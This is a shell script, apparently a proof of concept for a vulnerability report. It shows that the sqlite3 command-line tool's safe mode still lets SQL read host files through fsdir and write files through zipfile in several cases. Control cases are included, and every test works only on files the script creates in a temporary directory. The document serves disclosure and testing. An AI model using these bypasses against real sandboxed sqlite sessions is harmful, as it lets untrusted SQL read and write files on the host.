#!/bin/sh
# SHELL-01 PoC: CLI safe mode leaves the fsdir/zipfile virtual tables (and
# tryeval) usable on the active connection.
# Tested on sqlite/sqlite master f287777 (2026-12-06), built with zlib.
#
# Usage: ./run_shell01_poc.sh /path/to/sqlite3
set -u
S=${1:?usage: $0 /path/to/sqlite3}
W=$(mktemp -d)
cd "$W" || exit 1
echo "TOP SECRET host file" > secret.txt
"$S" existing.db "create table t(x);"

hdr(){ printf '\n===== %s =====\n' "$1"; }

hdr "Case A: sqlite3 --safe EXISTING.db"
"$S" --safe existing.db "select 'fsdir read: ' || cast(data as text) from fsdir('secret.txt');"
"$S" --safe existing.db "create virtual table temp.z using zipfile('A_written.zip');
                         insert into temp.z(name,data) values('a.txt','written under --safe');"
"$S" --safe existing.db "select 'tryeval: ' || tryeval('select 42');"
[ -f A_written.zip ] && echo "RESULT: file created under --safe: $(unzip -p A_written.zip a.txt)"

hdr "Case A control: sqlite3 --safe NEW.db (expected: blocked)"
"$S" --safe new.db "select data from fsdir('secret.txt');"

hdr "Case B: .safe issued while a database is already open"
cat > b.sql <<'EOF'
.safe
select 'fsdir read: ' || cast(data as text) from fsdir('secret.txt');
create virtual table temp.z using zipfile('B_written.zip');
insert into temp.z(name,data) values('a.txt','written after .safe');
EOF
"$S" existing.db < b.sql
[ -f B_written.zip ] && echo "RESULT: file created after .safe: $(unzip -p B_written.zip a.txt)"

hdr "Case C: the header that .recover emits (.dbconfig before .safe), NEW output db"
"$S" existing.db .recover | head -2
cat > c.sql <<'EOF'
.dbconfig defensive off
.safe
select 'fsdir read: ' || cast(data as text) from fsdir('secret.txt');
create virtual table temp.z using zipfile('C_written.zip');
insert into temp.z(name,data) values('a.txt','written inside recover-style script');
EOF
"$S" brand_new_output.db < c.sql
[ -f C_written.zip ] && echo "RESULT: file created by recover-style script: $(unzip -p C_written.zip a.txt)"

hdr "Control: functions ARE blocked (safeModeAuth is installed)"
"$S" --safe existing.db "select readfile('secret.txt');"

echo; echo "workdir: $W"
